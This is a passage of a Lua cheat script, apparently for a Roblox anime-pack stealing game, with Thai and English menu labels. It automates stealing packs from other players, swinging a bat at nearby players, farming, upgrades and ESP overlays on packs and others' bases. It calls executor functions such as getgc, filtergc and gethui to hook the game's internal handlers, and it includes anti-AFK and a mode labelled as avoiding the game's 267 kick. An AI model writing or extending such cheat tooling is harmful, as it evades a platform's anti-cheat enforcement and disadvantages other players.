                                        VirtualUser:ClickButton2(Vector2.new())
                                        end)
                                        end
                                        end))

                                        -- ==============================================================================
                                        -- BUILD 2K PRISM TABS & CONTROLS
                                        -- ==============================================================================
                                        local farmTab = UI:Tab("FARM & STEAL")
                                        local upgTab = UI:Tab("UPGRADES")
                                        local towerTab = UI:Tab("TOWER & DUNGEON")
                                        local settingsTab = UI:Tab("SETTINGS")

                                        do
                                        -- TAB 1: FARM & STEAL
                                        local stealSec = farmTab:Section("P1/P5 // ขโมยแพ็คอัตโนมัติ (AUTO STEAL)")

                                        local autoStealToggle = stealSec:Toggle({
                                        Name = "ขโมยแพ็ค & กลับฐานอัตโนมัติ (AUTO STEAL PACKS)",
                                        Desc = "วาร์ปขโมย + ส่งเข้า SafeZone กันโดนบอทตี",
                                        Default = S.AutoStealPacks,
                                        Callback = function(v)
                                        S.AutoStealPacks = v
                                        saveSettings()
                                        UI:SetStatus("Auto Steal Packs: " .. (v and "ON" or "OFF"))
                                        end,
                                        })

                                        stealSec:Dropdown({
                                        Name = "โหมดเลือกเป้าหมาย (TARGET MODE)",
                                        Options = { "Best Value", "Nearest", "Specific Stage" },
                                        Default = S.StealMode,
                                        Callback = function(v) S.StealMode = v saveSettings() end,
                                        })

                                        stealSec:Dropdown({
                                        Name = "เลือกด่านที่ต้องการ (STAGE FILTER)",
                                        Options = STAGE_OPTIONS,
                                        Default = S.SelectedStage,
                                        Callback = function(v) S.SelectedStage = v saveSettings() end,
                                        })

                                        stealSec:Toggle({
                                        Name = "เฉพาะด่านที่ความเร็วไหว (SAFE STAGE ONLY)",
                                        Desc = "กันวาร์ปข้ามไปด่านสูงแล้วโดนบอทไล่ตีตาย",
                                        Default = S.SafeStageOnly,
                                        Callback = function(v) S.SafeStageOnly = v saveSettings() end,
                                        })

                                        stealSec:Dropdown({
                                        Name = "ความหายากขั้นต่ำ (MIN RARITY)",
                                        Options = RARITY_OPTIONS,
                                        Default = S.MinStealRarity,
                                        Callback = function(v) S.MinStealRarity = v saveSettings() end,
                                        })

                                        stealSec:Dropdown({
                                        Name = "กรองกลายพันธุ์ (MUTATION FILTER)",
                                        Options = MUTATION_FILTER_OPTIONS,
                                        Default = S.MutationFilter,
                                        Callback = function(v) S.MutationFilter = v saveSettings() end,
                                        })

                                        stealSec:Dropdown({
                                        Name = "รูปแบบการเคลื่อนที่ (MOVE MODE)",
                                        Options = { "Legit Walk", "Fast Walk" },
                                        Default = S.MoveMode,
                                        Callback = function(v) S.MoveMode = v saveSettings() end,
                                        })

                                        stealSec:Toggle({
                                        Name = "โหมดห้ามวาร์ป กันเตะ 267 (NO-WARP ANTI-267)",
                                        Desc = "บังคับเดินด้วยความเร็วจริงของตัวละคร ห้ามวาร์ปทุกกรณี",
                                        Default = S.NoWarpSafe,
                                        Callback = function(v)
                                        S.NoWarpSafe = v
                                        saveSettings()
                                        if v then
                                        stopWalk() end
                                        end,
                                        })

                                        local baseSec = farmTab:Section("P0/P4 // จัดการฐาน & เปิดแพ็คอัตโนมัติ (BASE)")

                                        baseSec:Toggle({
                                        Name = "วางแพ็คจากกระเป๋าอัตโนมัติ (AUTO PLACE PACKS)",
                                        Default = S.AutoPlacePacks,
                                        Callback = function(v) S.AutoPlacePacks = v saveSettings() end,
                                        })

                                        baseSec:Toggle({
                                        Name = "เปิดแพ็คที่โตเสร็จอัตโนมัติ (AUTO OPEN GROWN)",
                                        Default = S.AutoOpenPacks,
                                        Callback = function(v) S.AutoOpenPacks = v saveSettings() end,
                                        })

                                        baseSec:Toggle({
                                        Name = "เก็บเงินในฐานอัตโนมัติ (AUTO CLAIM CASH)",
                                        Default = S.AutoClaimCash,
                                        Callback = function(v) S.AutoClaimCash = v saveSettings() end,
                                        })

                                        baseSec:Toggle({
                                        Name = "ใส่ตัวที่ดีที่สุดอัตโนมัติ (AUTO EQUIP BEST)",
                                        Default = S.AutoEquipBest,
                                        Callback = function(v) S.AutoEquipBest = v saveSettings() end,
                                        })

                                        local trainSec = farmTab:Section("P6 // ฝึกลู่วิ่ง & กิจกรรม (TREADMILL & EVENTS)")

                                        trainSec:Toggle({
                                        Name = "ขึ้นลู่วิ่งอัตโนมัติตอนว่าง (AUTO TRAIN)",
                                        Desc = "ความสำคัญต่ำสุด — ไปวิ่งเมื่อไม่มีคิวขโมย/วางแพ็ค",
                                        Default = S.AutoTrainTreadmill,
                                        Callback = function(v) S.AutoTrainTreadmill = v saveSettings() end,
                                        })

                                        trainSec:Toggle({
                                        Name = "ปั๊มแท็ปลู่วิ่งอัตโนมัติ (AUTO TAP SPEED)",
                                        Default = S.AutoTreadmillTap,
                                        Callback = function(v) S.AutoTreadmillTap = v saveSettings() end,
                                        })

                                        trainSec:Toggle({
                                        Name = "กดบูสต์ X2 ลู่วิ่งอัตโนมัติ (AUTO X2 BOOST)",
                                        Default = S.AutoTreadmillBoost,
                                        Callback = function(v) S.AutoTreadmillBoost = v saveSettings() end,
                                        })

                                        trainSec:Slider({
                                        Name = "หน่วงเวลากดบูสต์ (BOOST DELAY)",
                                        Min = 50, Max = 500, Step = 10,
                                        Default = S.BoostDelayMs,
                                        Suffix = " ms",
                                        Callback = function(v) S.BoostDelayMs = v saveSettings() end,
                                        })

                                        trainSec:Toggle({
                                        Name = "เก็บของอีเวนต์อัตโนมัติ (AUTO EVENT DROPS)",
                                        Desc = "เก็บ Mutation Drops / Meteors / Shadow Souls",
                                        Default = S.AutoEventDrops,
                                        Callback = function(v) S.AutoEventDrops = v saveSettings() end,
                                        })

                                        trainSec:Toggle({
                                        Name = "ตีผู้เล่นใกล้ตัวด้วยไม้เบสบอล (AUTO BAT SWING)",
                                        Default = S.AutoBatHit,
                                        Callback = function(v) S.AutoBatHit = v saveSettings() end,
                                        })

                                        -- TAB 2: UPGRADES
                                        local upgSec = upgTab:Section("อัปเกรด & รีเบิร์ธอัตโนมัติ (AUTO UPGRADES)")

                                        upgSec:Toggle({
                                        Name = "อัปเกรดลู่วิ่งอัตโนมัติ (AUTO UPGRADE TREADMILL)",
                                        Default = S.AutoUpgradeTreadmill,
                                        Callback = function(v) S.AutoUpgradeTreadmill = v saveSettings() end,
                                        })

                                        upgSec:Toggle({
                                        Name = "อัปเกรดช่องวางในฐาน (AUTO UPGRADE BASE)",
                                        Default = S.AutoUpgradeBase,
                                        Callback = function(v) S.AutoUpgradeBase = v saveSettings() end,
                                        })

                                        upgSec:Toggle({
                                        Name = "อัปเกรดเครื่องสุ่มโชค (AUTO UPGRADE LUCK)",
                                        Default = S.AutoUpgradeLuck,
                                        Callback = function(v) S.AutoUpgradeLuck = v saveSettings() end,
                                        })

                                        upgSec:Dropdown({
                                        Name = "โหมดซื้อเครื่องโชค (LUCK BUY MODE)",
                                        Options = { "One", "Max" },
                                        Default = S.LuckUpgradeMode,
                                        Callback = function(v) S.LuckUpgradeMode = v saveSettings() end,
                                        })

                                        upgSec:Toggle({
                                        Name = "รีเบิร์ธอัตโนมัติเมื่อความเร็วถึง (AUTO REBIRTH)",
                                        Default = S.AutoRebirth,
                                        Callback = function(v) S.AutoRebirth = v saveSettings() end,
                                        })

                                        local mutSec = upgTab:Section("รวมแพ็ค & ฟิวส์กลายพันธุ์ (MERGE & MUTATE)")

                                        mutSec:Toggle({
                                        Name = "รวมแพ็คซ้ำอัตโนมัติ (AUTO MERGE PACKS)",
                                        Default = S.AutoMergePacks,
                                        Callback = function(v) S.AutoMergePacks = v saveSettings() end,
                                        })

                                        mutSec:Toggle({
                                        Name = "ฟิวส์ตัวละคร 3 ตัวกลายพันธุ์ (AUTO FUSE MUTATE)",
                                        Default = S.AutoFuseMutate,
                                        Callback = function(v) S.AutoFuseMutate = v saveSettings() end,
                                        })

                                        local sellSec = upgTab:Section("ขายตัวละครอัตโนมัติ & รางวัล (SELL & REWARDS)")

                                        sellSec:Toggle({
                                        Name = "ขายตัวระดับต่ำอัตโนมัติ (AUTO SELL LOW UNITS)",
                                        Desc = "ข้ามตัวที่ Lock ไว้เสมอ",
                                        Default = S.AutoSellLowUnits,
                                        Callback = function(v) S.AutoSellLowUnits = v saveSettings() end,
                                        })

                                        sellSec:Dropdown({
                                        Name = "ขายระดับสูงสุดไม่เกิน (SELL MAX RARITY)",
                                        Options = { "Common", "Uncommon", "Rare", "Epic", "Legendary", "Mythical", "Cosmic" },
                                        Default = S.SellMaxRarity,
                                        Callback = function(v) S.SellMaxRarity = v saveSettings() end,
                                        })

                                        sellSec:Toggle({
                                        Name = "รับรางวัลรายวัน & ออฟไลน์อัตโนมัติ (AUTO CLAIM)",
                                        Default = S.AutoClaimRewards,
                                        Callback = function(v) S.AutoClaimRewards = v saveSettings() end,
                                        })

                                        sellSec:Button({
                                        Name = "รับเงินออฟไลน์ + รายวันตอนนี้ (CLAIM NOW)",
                                        Callback = function()
                                        if R_OfflineClaim then
                                        pcall(function() R_OfflineClaim:InvokeServer() end) end
                                        if R_DailyClaim then
                                        pcall(function() R_DailyClaim:InvokeServer() end) end
                                        UI:SetStatus("กดรับรางวัล Offline & Daily แล้ว")
                                        end,
                                        })

                                        -- TAB 3: TOWER & DUNGEON
                                        local twSec = towerTab:Section("P3 // หอคอย & ดันเจี้ยน (TOWERS & DUNGEONS)")

                                        twSec:Dropdown({
                                        Name = "เลือกระดับหอคอย (SELECT TOWER)",
                                        Options = TOWER_STAGE_OPTIONS,
                                        Default = S.SelectedTower,
                                        Callback = function(v) S.SelectedTower = v saveSettings() end,
                                        })

                                        twSec:Toggle({
                                        Name = "ลงหอคอยอัตโนมัติ (AUTO START TOWER)",
                                        Desc = "ส่งตัวละครที่ดีที่สุดเข้าตี + เปิด Auto ในหอคอย",
                                        Default = S.AutoTower,
                                        Callback = function(v) S.AutoTower = v saveSettings() end,
                                        })

                                        twSec:Button({
                                        Name = "กดออกหอคอยทันที (EXIT TOWER)",
                                        Callback = function()
                                        if R_TowersExit then
                                        pcall(function() R_TowersExit:FireServer() end) end
                                        end,
                                        })

                                        twSec:Button({
                                        Name = "วาร์ปไปประตู Dungeon (TP DUNGEON PORTAL)",
                                        Callback = function()
                                        local dp = Workspace:FindFirstChild("dungeon portal")
                                        local pos = dp and getModelPos(dp)
                                        if pos then
                                        handleManualMove(pos) end
                                        end,
                                        })

                                        twSec:Button({
                                        Name = "วาร์ปไปเครื่อง Mutate (TP MUTATE MACHINE)",
                                        Callback = function()
                                        local m2 = Workspace:FindFirstChild("Machine2")
                                        local pad = m2 and m2:FindFirstChild("MutationMachine")
                                        local pos = pad and getModelPos(pad)
                                        if pos then
                                        handleManualMove(pos) end
                                        end,
                                        })

                                        twSec:Button({
                                        Name = "วาร์ปไปเครื่อง Craft (TP CRAFT MACHINE)",
                                        Callback = function()
                                        local cm = Workspace:FindFirstChild("CraftingMachine")
                                        local pos = cm and getModelPos(cm)
                                        if pos then
                                        handleManualMove(pos) end
                                        end,
                                        })

                                        -- TAB 4: SETTINGS & ESP
                                        local setSec = settingsTab:Section("ตั้งค่าหน้าต่าง & ลำดับความสำคัญ (PRIORITY)")

                                        setSec:Label("ลำดับความสำคัญ: P1 ส่งแพ็คเข้า SafeZone > P2 ของอีเวนต์ > P3 หอคอย > P4 วางแพ็ค > P5 ขโมยแพ็ค > P6 ลู่วิ่ง")

                                        setSec:Toggle({
                                        Name = "กันเตะ AFK (ANTI-AFK)",
                                        Default = S.AntiAFK,
                                        Callback = function(v) S.AntiAFK = v saveSettings() end,
                                        })

                                        setSec:Toggle({
                                        Name = "ESP แพ็คในด่าน (PACK ESP)",
                                        Default = S.EspPacks,
                                        Callback = function(v) S.EspPacks = v saveSettings() end,
                                        })

                                        setSec:Dropdown({
                                        Name = "ความหายากขั้นต่ำ ESP (ESP MIN RARITY)",
                                        Options = RARITY_OPTIONS,
                                        Default = S.EspMinRarity,
                                        Callback = function(v) S.EspMinRarity = v saveSettings() end,
                                        })

                                        setSec:Toggle({
                                        Name = "ESP ฐานผู้เล่นอื่น (PLOTS ESP)",
                                        Default = S.EspPlots,
                                        Callback = function(v) S.EspPlots = v saveSettings() end,
                                        })

                                        setSec:Dropdown({
                                        Name = "ธีมสี (THEME)",
                                        Options = { "Amethyst", "Ice", "Aurora", "Ember", "Magma", "Toxic", "Mono" },
                                        Default = UI.CurrentThemeName or CONFIG.Theme,
                                        Callback = function(themeName)
                                        if Themes[themeName] then
                                        CONFIG.Theme = themeName
                                        UI:SetAccent(themeName)
                                        currentTheme = Themes[themeName]
                                        currentColorSequence = buildColorSequence(currentTheme)
                                        end
                                        end,
                                        })

                                        setSec:Keybind({
                                        Name = "ปุ่มเปิด/ปิดเมนู (TOGGLE KEY)",
                                        Default = UI.ToggleKey,
                                        Changed = function(newKey)
                                        UI.ToggleKey = newKey
                                        end,
                                        })

                                        setSec:Button({
                                        Name = "หยุดฟาร์มทั้งหมดทันที (SAFE STOP ALL)",
                                        Callback = function()
                                        S.AutoStealPacks = false
                                        S.AutoPlacePacks = false
                                        S.AutoTrainTreadmill = false
                                        S.AutoTower = false
                                        saveSettings()
                                        autoStealToggle:Set(false, true)
                                        UI:SetStatus("หยุดฟาร์มทั้งหมดแล้ว")
                                        end,
                                        })

                                        setSec:Button({
                                        Name = "ทำลายสคริปต์ (DESTROY UI)",
                                        Callback = function()
                                        cleanupHub()
                                        UI:Destroy()
                                        end,
                                        })
                                        end

                                        -- (Player stat overrides removed per user request)

                                        -- ==============================================================================
                                        -- ESP MANAGER (Lightweight 0.6s)
                                        -- ==============================================================================
                                        local espFolder = Instance.new("Folder")
                                        espFolder.Name = "TwoK_AnimePack_ESP"
                                        local espParent = nil
                                        if gethui then
                                        local okH, h = pcall(gethui)
                                        if okH and typeof(h) == "Instance" then
                                        espParent = h end
                                        end
                                        if not espParent then
                                        local okCore = pcall(function()
                                        local cg = game:GetService("CoreGui")
                                        local p = Instance.new("Folder")
                                        p.Parent = cg
                                        p:Destroy()
                                        espParent = cg
                                        end)
                                        espParent = okCore and espParent or LocalPlayer:WaitForChild("PlayerGui")
                                        end
                                        espFolder.Parent = espParent
                                        mainMaid:GiveTask(espFolder)

                                        local espObjects = {}
                                        local function updateEspTag(key, adorneeModel, text, color)
                                        local part = adorneeModel:IsA("BasePart") and adorneeModel or adorneeModel.PrimaryPart or adorneeModel:FindFirstChildWhichIsA("BasePart", true)
                                        if not part then
                                        return end
                                        local bb = espObjects[key]
                                        if not bb or not bb.Parent then
                                        bb = Instance.new("BillboardGui")
                                        bb.Name = key
                                        bb.AlwaysOnTop = true
                                        bb.Size = UDim2.fromOffset(170, 32)
                                        bb.StudsOffset = Vector3.new(0, 4, 0)
                                        bb.MaxDistance = 4000
                                        local lbl = Instance.new("TextLabel")
                                        lbl.Name = "Tag"
                                        lbl.Size = UDim2.fromScale(1, 1)
                                        lbl.BackgroundTransparency = 1
                                        lbl.Font = Enum.Font.GothamBold
                                        lbl.TextSize = 13
                                        lbl.TextStrokeTransparency = 0.25
                                        lbl.Parent = bb
                                        bb.Parent = espFolder
                                        espObjects[key] = bb
                                        end
                                        bb.Adornee = part
                                        local lbl = bb:FindFirstChild("Tag")
                                        if lbl then
                                        lbl.Text = text
                                        lbl.TextColor3 = color
                                        end
                                        end

                                        -- ==============================================================================
                                        -- PASSIVE NON-MOVEMENT LOOP [P0] (Never blocks Movement Priority Scheduler)
                                        -- ==============================================================================
                                        local openedPackCooldown = {}
                                        local lastCashClaimAt = 0
                                        local lastEquipBestAt = 0
                                        local lastUpgradeAt = 0
                                        local lastMutateAt = 0
                                        local lastSellAt = 0
                                        local lastRewardAt = 0
                                        local lastBatAt = 0
                                        local lastEspAt = 0
                                        local eventBackoff = {}

                                        local DiscoverModule = nil
                                        pcall(function()
                                        local uiMod = ReplicatedStorage:FindFirstChild("UI")
                                        local mods = uiMod and uiMod:FindFirstChild("Modules")
                                        local disc = mods and mods:FindFirstChild("Discover")
                                        if disc and disc:IsA("ModuleScript") then
                                        DiscoverModule = require(disc)
                                        end
                                        end)

                                        local discoverDismissFn = nil
                                        local lastDiscoverScanAt = 0
                                        local lastDiscoverClickAt = 0
                                        local fakeClickInput = { UserInputType = Enum.UserInputType.MouseButton1, KeyCode = Enum.KeyCode.Unknown }

                                        local function tryDismissDiscover(now)
                                        local dui = DiscoverModule and DiscoverModule.UI
                                        if not (dui and dui.Enabled) then
                                        return end
                                        local msg = dui:FindFirstChild("ClickAnywhereMSG")
                                        if not (msg and msg:IsA("GuiObject") and msg.Visible) then
                                        return end
                                        if now - lastDiscoverClickAt < 0.2 then
                                        return end
                                        lastDiscoverClickAt = now

                                        if not discoverDismissFn and (now - lastDiscoverScanAt >= 2) then
                                        lastDiscoverScanAt = now
                                        pcall(function()
                                        if type(filtergc) == "function" then
                                        local fns = filtergc("function", { Upvalues = { msg }, Constants = { "MouseButton1" } })
                                        if type(fns) == "table" and fns[1] then
                                        discoverDismissFn = fns[1]
                                        end
                                    elseif type(getgc) == "function" then
                                        for _, obj in ipairs(getgc(false)) do
                                        if type(obj) == "function" and (not iscclosure or not iscclosure(obj)) then
                                        local okU, ups = pcall(debug.getupvalues, obj)
                                        if okU and type(ups) == "table" and type(ups[1]) == "boolean" and ups[3] == msg then
                                        discoverDismissFn = obj
                                        break
                                        end
                                        end
                                        end
                                        end
                                    end)
                                end

                                if discoverDismissFn then
                                    pcall(discoverDismissFn, fakeClickInput)
                                end
                            end

                            mainMaid:GiveTask(task.spawn(function()
                                while isScriptAlive() do
                                    pcall(function()
                                        local now = os.clock()
                                        local root = getRoot()

                                        -- 1. Auto Treadmill Tap & Boost Popup Clicker
                                        if S.AutoTreadmillTap and isTrainingOnTreadmill() and R_TreadmillAutoTap then
                                        pcall(function() R_TreadmillAutoTap:FireServer() end)
                                        end
                                        if S.AutoTreadmillBoost and isTrainingOnTreadmill() then
                                        clickTreadmillBoostPopup()
                                        end

                                        -- 2. Auto Claim Plot Cash (only when genuinely near base chest <= 16 studs)
                                        if S.AutoClaimCash and root and (now - lastCashClaimAt >= 1.5) then
                                        local plot = getMyPlot()
                                        local chest = plot and plot:FindFirstChild("Chest")
                                        local tuff = chest and chest:FindFirstChild("Tuff")
                                        if tuff and tuff:IsA("BasePart") and (tuff.Position - root.Position).Magnitude <= 16 then
                                        lastCashClaimAt = now
                                        touchPart(tuff)
                                        end
                                        end

                                        -- 3. Auto Open Grown Packs in Base (ServerClock synced) & Auto-Dismiss Discover Overlay
                                        if S.AutoOpenPacks then
                                        tryDismissDiscover(now)
                                        end
                                        if S.AutoOpenPacks and R_PacksOpenOwned and PlayerData then
                                        local inv = PlayerData.Get("Inventory")
                                        local placed = inv and inv.Packs and inv.Packs.Placed
                                        if type(placed) == "table" then
                                        local srvNow = (ServerClock and ServerClock.Now and ServerClock.Now()) or os.time()
                                        for id, rec in pairs(placed) do
                                        local pid = (type(rec) == "table" and rec.Id) or id
                                        if type(rec) == "table" and rec.Kind ~= "Character" and (now >= (openedPackCooldown[pid] or 0)) then
                                        local endsAt = tonumber(rec.GrowthEndsAt) or 0
                                        if endsAt <= srvNow then
                                        openedPackCooldown[pid] = now + 2.5
                                        task.spawn(function()
                                        pcall(function() R_PacksOpenOwned:InvokeServer(pid) end)
                                        end)
                                        end
                                        end
                                        end
                                    end
                                end

                                -- 4. Auto Equip Best
                                if S.AutoEquipBest and R_PacksEquipBest and (now - lastEquipBestAt >= 4.0) then
                                    lastEquipBestAt = now
                                    task.spawn(function()
                                        pcall(function() R_PacksEquipBest:InvokeServer({}) end)
                                    end)
                                end

                                -- 5. Auto Merge Same Packs & Auto Fuse 3x Mutate
                                if (S.AutoMergePacks or S.AutoFuseMutate) and PlayerData and (now - lastMutateAt >= 2.2) then
                                    lastMutateAt = now
                                    local inv = PlayerData.Get("Inventory")
                                    local bp = inv and inv.Packs and inv.Packs.Backpack
                                    if type(bp) == "table" then
                                        if S.AutoMergePacks and (R_MutateMergeAll or R_MutateMerge) then
                                        local seen = {}
                                        for id, rec in pairs(bp) do
                                        local pid = (type(rec) == "table" and rec.Id) or id
                                        if type(rec) == "table" and rec.Kind ~= "Character" and not rec.Locked then
                                        local key = tostring(rec.PackName or rec.Name)
                                        if seen[key] then
                                        if R_MutateMergeAll then
                                        pcall(function() R_MutateMergeAll:InvokeServer(pid) end)
                                    elseif R_MutateMerge then
                                        pcall(function() R_MutateMerge:InvokeServer({ seen[key], pid }) end)
                                        end
                                        break
                                    else
                                        seen[key] = pid
                                        end
                                        end
                                        end
                                    end

                                    if S.AutoFuseMutate and R_MutateFuse then
                                        local groups = {}
                                        for id, rec in pairs(bp) do
                                        local pid = (type(rec) == "table" and rec.Id) or id
                                        if type(rec) == "table" and rec.Kind == "Character" and not rec.Locked and rec.Mutation ~= "Mystic" then
                                        local key = tostring(rec.CharacterName) .. "|" .. tostring(rec.Mutation or "None")
                                        groups[key] = groups[key] or {}
                                        table.insert(groups[key], pid)
                                        if #groups[key] >= 3 then
                                        local fuseIds = { groups[key][1], groups[key][2], groups[key][3] }
                                        pcall(function() R_MutateFuse:InvokeServer(fuseIds) end)
                                        break
                                        end
                                        end
                                        end
                                    end
                                end
                            end

                            -- 6. Auto Sell Low Units
                            if S.AutoSellLowUnits and R_EconomySellItems and PlayerData and (now - lastSellAt >= 3.0) then
                                lastSellAt = now
                                local inv = PlayerData.Get("Inventory")
                                local bp = inv and inv.Packs and inv.Packs.Backpack
                                local maxSellRank = getRarityRank(S.SellMaxRarity)
                                if type(bp) == "table" then
                                    local sellIds = {}
                                    for id, rec in pairs(bp) do
                                        local pid = (type(rec) == "table" and rec.Id) or id
                                        if type(rec) == "table" and rec.Kind == "Character" and not rec.Locked then
                                        local charInfo = CharacterConfig and CharacterConfig.Get and CharacterConfig.Get(rec.CharacterName)
                                        local r = rec.Rarity or (charInfo and charInfo.Rarity) or "Common"
                                        if getRarityRank(r) <= maxSellRank and not rec.Mutation then
                                        table.insert(sellIds, pid)
                                        if #sellIds >= 50 then
                                        break end
                                        end
                                        end
                                        end
                                        if #sellIds > 0 then
                                        pcall(function() R_EconomySellItems:InvokeServer(sellIds) end)
                                        end
                                    end
                                end

                                -- 7. Auto Upgrades (Validated against Cash before invoking Remotes)
                                if (S.AutoUpgradeLuck or S.AutoUpgradeTreadmill or S.AutoUpgradeBase or S.AutoRebirth) and (now - lastUpgradeAt >= 2.0) then
                                    lastUpgradeAt = now
                                    local curCash = getCash()
                                    if S.AutoUpgradeLuck and R_LuckUpgrade then
                                        local luckLv = tonumber(LocalPlayer:GetAttribute("HatchLuckLevel")) or 1
                                        local luckPrice = LuckMachineConfig and LuckMachineConfig.GetPrice and LuckMachineConfig.GetPrice(luckLv) or 0
                                        if curCash >= luckPrice then
                                        pcall(function() R_LuckUpgrade:InvokeServer(S.LuckUpgradeMode or "One") end)
                                        end
                                    end
                                    if S.AutoUpgradeTreadmill and R_TreadmillUpgrade then
                                        local tmLv = LocalPlayer:GetAttribute("TreadmillLevel") or "Level1"
                                        local tmPrice = TreadmillConfig and TreadmillConfig.GetPriceForNextLevel and TreadmillConfig.GetPriceForNextLevel(tmLv)
                                        if tmPrice and curCash >= tmPrice then
                                        pcall(function() R_TreadmillUpgrade:InvokeServer({}) end)
                                        end
                                    end
                                    if S.AutoUpgradeBase and R_BaseUpgradePurchase and PlayerData then
                                        local baseLv = tonumber(PlayerData.Get("BaseUpgradeLevel")) or 1
                                        local prices = BaseUpgradeConfig and BaseUpgradeConfig.Prices
                                        local basePrice = prices and prices[baseLv]
                                        if basePrice and curCash >= basePrice then
                                        pcall(function() R_BaseUpgradePurchase:InvokeServer({}) end)
                                        end
                                    end
                                    if S.AutoRebirth and R_RebirthRequest and RebirthUtil then
                                        local cnt = RebirthUtil.GetCount(LocalPlayer)
                                        local req = RebirthUtil.GetRequirement(cnt)
                                        if getSpeed() >= req then
                                        pcall(function() R_RebirthRequest:InvokeServer() end)
                                        end
                                    end
                                end

                                -- 8. Auto Claim Rewards
                                if S.AutoClaimRewards and (now - lastRewardAt >= 15.0) then
                                    lastRewardAt = now
                                    if R_OfflineClaim and PlayerData then
                                        local pe = PlayerData.Get("PendingEarnings")
                                        if type(pe) == "table" and next(pe) ~= nil then
                                        pcall(function() R_OfflineClaim:InvokeServer() end)
                                        end
                                    end
                                    if R_DailyClaim then
                                        pcall(function() R_DailyClaim:InvokeServer() end)
                                    end
                                end

                                -- 9. Auto Bat Swing Nearby
                                if S.AutoBatHit and R_BatSwing and root and (now - lastBatAt >= 0.85) then
                                    local char = getChar()
                                    local bat = char and char:FindFirstChild("Bat")
                                    if not bat then
                                        local bp = LocalPlayer:FindFirstChild("Backpack")
                                        local bpBat = bp and bp:FindFirstChild("Bat")
                                        local hum = getHum(char)
                                        if bpBat and hum then
                                        pcall(function() hum:EquipTool(bpBat) end) end
                                        bat = bpBat
                                        end
                                        if bat then
                                        local targets = {}
                                        for _, plr in ipairs(Players:GetPlayers()) do
                                        if plr ~= LocalPlayer and plr.Character then
                                        local tr = plr.Character:FindFirstChild("HumanoidRootPart")
                                        if tr and (tr.Position - root.Position).Magnitude <= S.BatRange then
                                        table.insert(targets, plr.Character)
                                        end
                                        end
                                        end
                                        if #targets > 0 then
                                        lastBatAt = now
                                        pcall(function() R_BatSwing:FireServer({ Targets = targets }) end)
                                        end
                                        end
                                    end

                                    -- 10. ESP Refresh (every 0.6s, isolated pcall)
                                    pcall(function()
                                        if root and (now - lastEspAt >= 0.6) then
                                        lastEspAt = now
                                        local activeKeys = {}
                                        if S.EspPacks then
                                        local g = Workspace:FindFirstChild("Game")
                                        local pf = g and g:FindFirstChild("Packs")
                                        local minR = getRarityRank(S.EspMinRarity)
                                        if pf then
                                        for _, st in ipairs(pf:GetChildren()) do
                                        local sp = st:FindFirstChild("SpawnedPacks")
                                        if sp then
                                        for _, m in ipairs(sp:GetChildren()) do
                                        if m:IsA("Model") and m.Name ~= "PackAreaRock" then
                                        local info = getPackInfoFromModel(m)
                                        if info.rank >= minR or info.mutation then
                                        local p = getModelPos(m)
                                        local dist = p and math.floor((p - root.Position).Magnitude) or 0
                                        local k = "P_" .. tostring(m:GetDebugId())
                                        activeKeys[k] = true
                                        local mutTag = info.mutation and ("[" .. tostring(info.mutation) .. "] ") or ""
                                        local col = info.mutation and Color3.fromRGB(255, 215, 70) or Color3.fromRGB(90, 235, 255)
                                        updateEspTag(k, m, string.format("%s%s (%s) [%dm]", mutTag, info.name, info.rarity, dist), col)
                                        end
                                        end
                                        end
                                        end
                                    end
                                end
                            end
                            if S.EspPlots then
                                local plots = Workspace:FindFirstChild("Plots")
                                if plots then
                                    for _, pl in ipairs(plots:GetChildren()) do
                                        local prim = pl:FindFirstChild("Primary")
                                        local sign = pl:FindFirstChild("Sign")
                                        if prim and sign then
                                        local summary = ""
                                        for _, d in ipairs(sign:GetDescendants()) do
                                        if d:IsA("TextLabel") and d.Text ~= "" and not string.find(d.Text, "UNOWNED", 1, true) then
                                        summary = d.Text
                                        break
                                        end
                                        end
                                        if summary ~= "" then
                                        local dist = math.floor((prim.Position - root.Position).Magnitude)
                                        local k = "PL_" .. pl.Name
                                        activeKeys[k] = true
                                        updateEspTag(k, prim, string.format("Base %s: %s [%dm]", pl.Name, summary, dist), Color3.fromRGB(160, 255, 140))
                                        end
                                        end
                                    end
                                end
                            end
                            for k, inst in pairs(espObjects) do
                                if not activeKeys[k] then
                                    if inst and inst.Parent then
                                        inst:Destroy() end
                                        espObjects[k] = nil
                                    end
                                end
                            end
                        end)
                    end)
                    task.wait(0.25)
                end
            end))

            -- ==============================================================================
            -- STRICT PRIORITY MOVEMENT SCHEDULER [P1 > P2 > P3 > P4 > P5 > P6]
            -- ==============================================================================
            local lastStealPromptAt = 0
            local lastTowerTryAt = 0
            local lastPlaceAt = 0
            local lockedStealPack = nil
            local placeBackoff = {}
            local placeAttemptCount = 0
            local baseFullUntil = 0
            local lastKnownBaseLv = 0
            local lastFullPlacedCount = nil
            local inTowerFight = false

            if R_TowersEvent and R_TowersEvent:IsA("RemoteEvent") then
                mainMaid:GiveTask(R_TowersEvent.OnClientEvent:Connect(function(ev)
                    if type(ev) == "table" then
                        if ev.Kind == "Spawn" or ev.Kind == "Floor" or ev.Kind == "Wave" then
                            inTowerFight = true
                        elseif ev.Kind == "Ended" or ev.Kind == "Finished" then
                                inTowerFight = false
                            end
                        end
                    end))
                end

                local function findPackTool(pid)
                    local char = getChar()
                    if char then
                        for _, t in ipairs(char:GetChildren()) do
                            if t:IsA("Tool") and t:GetAttribute("PackId") == pid then
                                return t, true end
                            end
                        end
                        local bp = LocalPlayer:FindFirstChild("Backpack")
                        if bp then
                            for _, t in ipairs(bp:GetChildren()) do
                                if t:IsA("Tool") and t:GetAttribute("PackId") == pid then
                                    return t, false end
                                end
                            end
                            return nil, false
                        end

                        mainMaid:GiveTask(task.spawn(function()
                            while isScriptAlive() do
                                pcall(function()
                                    local now = os.clock()
                                    local char = getChar()
                                    local root = getRoot(char)
                                    if not root then
                                        stopWalk()
                                        return
                                    end

                                    local didWork = false

                                    -- [P1] HIGHEST PRIORITY: Carrying a Stolen Pack -> Immediate SafeZone Return!
                                    if isStealingNow() then
                                        didWork = true
                                        lockedStealPack = nil
                                        UI:SetStatus("[P1] ถือแพ็คอยู่: กำลังวิ่งกลับเข้า SafeZone!")
                                        exitTreadmillIfNeeded()
                                        local homePos = getSafeHomePos()
                                        if isInSafeZone() and homePos then
                                        moveToPos(homePos, 5)
                                    else
                                        local targetZ = math.clamp(root.Position.Z, -415, -315)
                                        local entryPos = Vector3.new(1182, root.Position.Y, targetZ)
                                        moveToPos(entryPos, 4)
                                        end
                                        return
                                    end

                                    -- [P1.5] Manual Quick-Walk Button Goal
                                    if manualMoveTarget then
                                        didWork = true
                                        if moveToPos(manualMoveTarget, 5) then
                                        manualMoveTarget = nil
